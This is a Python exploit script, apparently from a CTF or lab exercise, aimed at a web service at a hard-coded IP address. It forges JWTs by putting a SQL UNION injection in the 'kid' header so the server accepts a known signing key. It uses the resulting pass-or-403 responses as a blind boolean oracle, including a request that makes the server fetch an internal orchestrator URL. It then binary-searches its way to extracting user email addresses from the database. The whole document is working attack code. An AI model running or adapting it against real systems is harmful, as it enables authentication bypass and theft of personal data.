import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=5, sl=0.12):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=25) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.7)
        except Exception: time.sleep(0.7)
    raise RuntimeError("oracle failed")
def extract(expr, L, label):
    out=""
    for i in range(1,L+1):
        lo,hi=32,126
        while lo<hi:
            mid=(lo+hi)//2
            if oracle(f"unicode(substr(({expr}),{i},1))>{mid}"): lo=mid+1
            else: hi=mid
        out+=chr(lo)
        print(f"[{label}] {i}/{L}: {out!r}", flush=True)
    return out
expr="SELECT group_concat(email,'|') FROM users WHERE email LIKE '%room%'"
s=extract(expr,27,"room27")
print("ROOM MATCH:",s,flush=True)
